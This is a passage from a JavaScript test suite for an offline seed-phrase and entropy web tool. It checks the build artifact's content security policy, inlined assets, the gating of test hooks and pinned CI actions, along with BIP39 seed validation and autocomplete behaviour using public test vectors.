  assert.ok(section, "SECURITY.md has no section on what the page cannot erase");
  // The limits themselves, not the advice after them, which names some too.
  const limits = section.split(/^\*\*What the page cannot erase\.\*\*/m)[1]?.split(/^\*\*/m)[0];
  assert.ok(limits, "the section does not list what the page cannot erase");
  for (const limit of [/typed? or paste/i, /clipboard history/i, /hibernation/i, /BigInt/]) assert.match(limits, limit);
  assert.match(security, /\(#what-the-page-can-and-cannot-erase\)/);
});

// CI cannot be the second machine, so the cross-machine claim rests on the
// reproductions log: every row names a date, a commit and a full SHA-256, the
// docs that make the claim point at the log, and a WASM claim needs a WASM
// module rebuilt in the pinned image.
test("cross-machine reproduction claims rest on the reproductions log", () => {
  const log = read("docs/Reproductions.md");
  const rows = log.split("\n").filter((line) => /^\| \d/.test(line));
  assert.ok(rows.length > 0, "the log records no reproduction");
  for (const row of rows) {
    assert.match(row, /^\| \d{4}-\d{2}-\d{2} \| `[0-9a-f]{7,40}`[^|]*\|[^|]+\| `[0-9a-f]{64}` \|[^|]+\|[^|]+\|$/, `malformed row: ${row}`);
  }
  for (const file of ["SECURITY.md", "README.md", "CONTRIBUTING.md"]) {
    const text = read(file);
    assert.doesNotMatch(text, /Cross-machine (byte )?identity is not claimed/i, `${file} still disclaims what the log records`);
    assert.match(text, /docs\/Reproductions\.md/, `${file} makes the claim without pointing at the log`);
  }
  assert.ok(rows.some((row) => /wasm-b64\.js/.test(row) && /dev image/i.test(row)), "the WASM claim needs a module rebuilt in the dev image");
});

const htmlFiles = [appFile];

ensureBuild();

for (const file of htmlFiles) {
  test(`${file} declares HTML5`, () => {
    assert.match(read(file), /^<!DOCTYPE html>/);
  });
  test(`${file} has a closing html element`, () => {
    assert.match(read(file), /<\/html>\s*$/);
  });
  test(`${file} includes the offline content security policy`, () => {
    assert.ok(read(file).includes("default-src 'none'"), `${file} is missing the offline CSP`);
  });
  test(`${file} contains application JavaScript`, () => {
    assert.ok(read(file).includes("<script>"), `${file} has no inline script`);
  });
  test(`${file} has no remote executable subresources`, () => {
    const html = read(file);
    assert.doesNotMatch(html, /<(script|iframe)[^>]+src=["' ]*https?:\/\//i);
    assert.doesNotMatch(html, /<link(?![^>]*rel="canonical")[^>]+href=["' ]*https?:\/\//i);
  });
  test(`${file} inlines the favicon from the published asset`, () => {
    const inlined = read(file).match(/<link rel="icon" type="image\/png" sizes="64x64" href="data:image\/png;base64,([A-Za-z0-9+/=]+)">/);
    assert.ok(inlined, `${file} has no inlined favicon`);
    assert.ok(
      Buffer.from(inlined[1], "base64").equals(readFileSync(join(root, "assets/favicon.png"))),
      `${file} favicon does not match assets/favicon.png`,
    );
  });
  test(`${file} ships none of the test-only browser-suite bridge`, () => {
    // The __entropyLabCrypto hook lets the browser suite reach app internals;
    // it is compiled in only for the harness's --test-hooks staging variant.
    const html = read(file);
    assert.doesNotMatch(html, /__ENTROPYLAB_TEST_HOOKS__|__entropyLabTest|__entropyLabCrypto|test-keys|Test dice/);
  });
  test(`${file} never fetches the header logo or favicon from assets`, () => {
    // The downloaded file has no assets/ beside it, so both have to travel
    // inside the document or the fixed header renders empty when air-gapped.
    // Asserted as an absence so it holds for the committed artifact on a pull
    // request too, which CI rebuilds only after the merge (see the head test
    // below); the inlined SVG markup itself is asserted on the sources.
    assert.doesNotMatch(read(file), /assets\/(logo-(dark|light)|favicon)\.(png|svg)/);
  });
}

test("the build inlines the header logo and SVG favicon from src/assets", () => {
  // Asserted on the sources rather than the committed artifact, which on a
  // pull request predates the change (CI rebuilds it only after the merge).
  const build = read("scripts/build.mjs");
  const template = read("src/index.html");
  for (const name of ["logo-dark", "logo-light", "favicon"]) {
    assert.ok(existsSync(join(root, "src/assets", `${name}.svg`)), `src/assets/${name}.svg is missing`);
  }
  assert.match(read("src/assets/favicon.svg"), /^<svg /);
  assert.match(build, /logoSvg\("logo-dark"\)/);
  assert.match(build, /logoSvg\("logo-light"\)/);
  assert.match(build, /read\("assets\/favicon\.svg"\)/);
  assert.match(build, /\.split\(siteLogoSpan\)\.join\(siteLogo\)/);
  assert.match(read("src/shell.html"), /<span class="site-logo" aria-hidden="true"><\/span>/);
  assert.match(template, /<link rel="icon" type="image\/svg\+xml" href="data:image\/svg\+xml,\/\*@@FAVICON_SVG@@\*\/">/);
});

test("the browser-suite crypto bridge is gated out of the release build", () => {
  // The artifact check above is the invariant; this pins the mechanism so the
  // gate cannot be dropped without a red test: the hook in app.js must sit
  // behind the build-time flag, and the build must default that flag off and
  // refuse to write a hooks build over the release artifact.
  assert.match(read("src/js/app.js"), /if \(__ENTROPYLAB_TEST_HOOKS__ && globalThis\.__entropyLabTest\) globalThis\.__entropyLabCrypto = /);
  const build = read("scripts/build.mjs");
  // The define object may carry other build-time flags (the preview flag);
  // the test-hooks entry itself must still default off.
  assert.match(build, /define: \{\s*__ENTROPYLAB_TEST_HOOKS__: testHooks \? "true" : "false"[,\s]/);
  assert.match(build, /--test-hooks requires --out outside the repository root/);
});

test("the document head declares its link-preview card", () => {
  // Asserted on the template, not the committed artifact: CI rebuilds and
  // commits entropylab.html only after a merge, so the committed artifact on a
  // pull request predates any head change. The build stamps this markup into
  // the output verbatim.
  // The og:image URL is fetched only by link-preview crawlers, never by the
  // app; browsers do not load it, so the offline CSP and the no-egress rule
  // are unaffected. The asset ships in the deployed assets/ directory.
  const template = read("src/index.html");
  for (const tag of [
    '<meta name="description" content="',
    '<meta property="og:title" content="EntropyLab">',
    '<meta property="og:type" content="website">',
    '<meta property="og:url" content="https://entropylab.online/">',
    '<meta property="og:description" content="',
    '<meta property="og:image" content="https://entropylab.online/assets/entropylab-social.png">',
    '<meta property="og:image:width" content="1200">',
    '<meta property="og:image:height" content="630">',
    '<meta name="twitter:card" content="summary_large_image">',
    '<meta name="twitter:image" content="https://entropylab.online/assets/entropylab-social.png">',
  ]) {
    assert.ok(template.includes(tag), `src/index.html is missing ${tag}`);
  }
});

test("the link-preview card asset is a 1200x630 PNG", () => {
  const png = readFileSync(join(root, "assets/entropylab-social.png"));
  const signature = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  assert.ok(png.subarray(0, 8).equals(signature), "not a PNG file");
  // IHDR width and height are the big-endian uint32s at bytes 16 and 20.
  assert.equal(png.readUInt32BE(16), 1200, "social card width must be 1200");
  assert.equal(png.readUInt32BE(20), 630, "social card height must be 630");
});

test("repository source has no unresolved merge markers", () => {
  const offenders = [];
  const walk = (dir) => {
    for (const entry of readdirSync(dir, { withFileTypes: true })) {
      const name = entry.name;
      const path = join(dir, name);
      if (name === ".git" || name === "node_modules" || name.endsWith(".png")) continue;
      if (entry.isSymbolicLink()) continue;
      if (entry.isDirectory()) {
        walk(path);
      } else {
        const lines = readFileSync(path, "utf8").split("\n");
        if (lines.some((line) => /^(<<<<<<<|=======|>>>>>>>)/.test(line))) {
          offenders.push(relative(root, path));
        }
      }
    }
  };
  walk(root);
  assert.deepEqual(offenders, [], `unresolved merge markers in: ${offenders.join(", ")}`);
});

test("GitHub Actions are pinned to commit SHAs", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  const uses = [...workflow.matchAll(/^\s*-?\s*uses:\s*(\S+)/gm)].map((match) => match[1]);
  assert.ok(uses.length >= 5, "expected third-party actions in ci-cd.yml");
  for (const spec of uses) {
    assert.match(spec, /@[0-9a-f]{40}$/, `${spec} must be pinned to a 40-character commit SHA`);
  }
  assert.match(read(".github/dependabot.yml"), /package-ecosystem:\s*github-actions/);
});

// A seed phrase is read through the normalizer, which turns every non-letter
// into a separator. Punctuation between two letters would silently split a
// word and derive a different phrase; refuse it, while CSV/JSON separators
// still work. The expected messages are the owner-approved wording.
test("seed text refuses punctuation inside a word but keeps CSV and JSON separators", async () => {
  const { loadAppFunctions } = await import("./app-slice-harness.mjs");
  const note = (message, values = {}) => message.replace(/\{(\w+)\}/g, (_, key) => String(values[key] ?? `{${key}}`));
  const slice = await loadAppFunctions(["hodlValidateMnemonic", "hodlValidateTargetMnemonic"], { stubs: { hodlNote: note } });
  const twelve = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about";
  const hyphenated = twelve.replace("abandon", "aban-don");
  const dotted = twelve.replace("abandon", "aban.don");
  const digit = twelve.replace("abandon", "abandon1");
  const punctuation = (n) => `Word ${n} has punctuation inside it. Remove the punctuation, or replace it with a space if it joins two words.`;
  const oldDigit = "Seed words are the BIP39 English list: remove digits and non-ASCII characters.";

  for (const [text, n] of [[hyphenated, 1], [dotted, 1]]) {
    const result = slice.hodlValidateMnemonic(text);
    assert.equal(result.ok, false);
    assert.equal(result.error, punctuation(n));
    const target = slice.hodlValidateTargetMnemonic(text, 12);
    assert.equal(target.ok, false);
    assert.equal(target.error, punctuation(n));
  }

  const comma = twelve.replace(/ /g, ",");
  const json = `[${twelve.split(" ").map((word) => `"${word}"`).join(",")}]`;
  for (const text of [comma, json, `${twelve}.`]) {
    assert.equal(slice.hodlValidateMnemonic(text).ok, true, text);
    assert.equal(slice.hodlValidateTargetMnemonic(text, 12).ok, true, text);
  }

  const hyphenatedAll = twelve.replace(/ /g, "-");
  const allWords = twelve.split(" ");
  for (const validate of [() => slice.hodlValidateMnemonic(hyphenatedAll), () => slice.hodlValidateTargetMnemonic(hyphenatedAll, 12)]) {
    const result = validate();
    assert.equal(result.ok, false);
    assert.equal(result.error, punctuation(1));
    for (const word of allWords) assert.equal(result.error.includes(word), false, `the message must not quote ${word}`);
  }

  const dottedThird = twelve.split(" ");
  dottedThird[2] = "aban.don";
  for (const validate of [() => slice.hodlValidateMnemonic(dottedThird.join(" ")), () => slice.hodlValidateTargetMnemonic(dottedThird.join(" "), 12)]) {
    const result = validate();
    assert.equal(result.ok, false);
    assert.equal(result.error, punctuation(3));
  }

  const jsonDotted = `[${twelve.split(" ").map((word, index) => `"${index === 1 ? "ab.ility" : word}"`).join(",")}]`;
  for (const validate of [() => slice.hodlValidateMnemonic(jsonDotted), () => slice.hodlValidateTargetMnemonic(jsonDotted, 12)]) {
    const result = validate();
    assert.equal(result.ok, false);
    assert.equal(result.error, punctuation(2));
  }

  // A token with no letters is not a word: the normalizer turns every
  // non-letter into a separator, so a lone "." or "-" must not shift the
  // position the message reports.
  const validators = [
    (text) => slice.hodlValidateMnemonic(text),
    (text) => slice.hodlValidateTargetMnemonic(text, 12),
  ];
  for (const validate of validators) {
    assert.deepEqual(validate(". " + dotted).error, validate(dotted).error, "a lone period is not a word");
  }
  const second = twelve.replace(/abandon (abandon)/, "abandon aban.don");
  assert.notEqual(second, twelve, "fixture: the second word carries the punctuation");
  assert.equal(slice.hodlValidateMnemonic(second).ok, false, "fixture: the dotted second word is refused");
  for (const validate of validators) {
    assert.deepEqual(
      validate("abandon - " + second.slice("abandon ".length)).error,
      validate(second).error,
      "a lone hyphen is not a word",
    );
  }

  const mixed = twelve.replace("abandon", "aban-don1");
  assert.equal(slice.hodlValidateMnemonic(mixed).error, oldDigit);
  assert.equal(slice.hodlValidateTargetMnemonic(mixed, 12).error, oldDigit);
  assert.equal(slice.hodlValidateMnemonic(digit).error, oldDigit);
  assert.equal(slice.hodlValidateTargetMnemonic(digit, 12).error, oldDigit);
});

test("seed helpers refuse punctuation inside a word", async () => {
  const { loadAppFunctions } = await import("./app-slice-harness.mjs");
  const note = (message, values = {}) => message.replace(/\{(\w+)\}/g, (_, key) => String(values[key] ?? `{${key}}`));
  const slice = await loadAppFunctions(["hodlSeedWordsToNumbers", "hodlTargetLastWords", "hodlLastWordCandidates"], { stubs: { hodlNote: note } });
  const hyphenated = "abandon-abandon" + " abandon".repeat(9) + " about";
  assert.equal(slice.hodlSeedWordsToNumbers(hyphenated), "");
  const partial = "abandon-abandon" + " abandon".repeat(8) + " about";
  assert.equal(slice.hodlTargetLastWords(partial, 12), null);
  assert.equal(slice.hodlLastWordCandidates(partial), null);
});

test("seed autocomplete completes the last word by the whole-list rule", async () => {
  const { loadAppFunctions } = await import("./app-slice-harness.mjs");
  const note = (message, values = {}) => message.replace(/\{(\w+)\}/g, (_, key) => String(values[key] ?? `{${key}}`));
  const documentStub = { getElementById: (id) => (id === "seed-autocomplete" ? { checked: true } : null) };
  const slice = await loadAppFunctions(["hodlAutocompleteSeedInput", "hodlSeedFinalWordContext"], {
    stubs: { document: documentStub, hodlNote: note },
    settable: ["hodlTargetWordCount"],
  });
  slice.__set.hodlTargetWordCount(12);
  const makeInput = (value) => ({
    value,
    selectionStart: value.length,
    selectionEnd: value.length,
    setRangeText(replacement, start, end) {
      this.value = this.value.slice(0, start) + replacement + this.value.slice(end);
      this.selectionStart = this.selectionEnd = start + replacement.length;
    },
  });
  const type = (value) => {
    const input = makeInput(value);
    return { input, completed: slice.hodlAutocompleteSeedInput(input, { inputType: "insertText" }) };
  };
  // BIP39 test vector for entropy 0x7f7f7f7f7f7f7f7f7f7f7f7f7f7f7f: a valid
  // 12-word phrase whose last word is "yellow".
  const first11 = "legal winner thank year wave sausage worth useful legal winner thank";
  // One typed letter as the last word: not completed. On the base the
  // checksum-valid candidates completed it to "yellow " from a single letter.
  let result = type(first11 + " y");
  assert.equal(result.completed, false);
  assert.equal(result.input.value, first11 + " y");
  // "ye" starts both "year" and "yellow" in the whole BIP39 list: not unique.
  result = type(first11 + " ye");
  assert.equal(result.completed, false);
  assert.equal(result.input.value, first11 + " ye");
  // "yel" is unique in the whole list: completed, with the trailing space.
  result = type(first11 + " yel");
  assert.equal(result.completed, true);
  assert.equal(result.input.value, first11 + " yellow ");
  // Words 1 and 2 swapped: every word is still on the list, but the phrase is
  // wrong. On the base the helper completed the last word from the WRONG
  // phrase's checksum-valid candidates (whichever of them starts with "y" or
  // "ye" is fixed by the wrong phrase's checksum bits; not asserted here), and
  // the field then read "Checksum valid". The whole-list rule refuses.
  const swapped = "winner legal thank year wave sausage worth useful legal winner thank";
  result = type(swapped + " y");
  assert.equal(result.completed, false);
  assert.equal(result.input.value, swapped + " y");
  result = type(swapped + " ye");
  assert.equal(result.completed, false);
  assert.equal(result.input.value, swapped + " ye");
  // A non-final word is unchanged: "aban" completes to "abandon ", "a" does not.
  result = type("aban");
  assert.equal(result.completed, true);
  assert.equal(result.input.value, "abandon ");
  result = type("a");
  assert.equal(result.completed, false);
  assert.equal(result.input.value, "a");
});
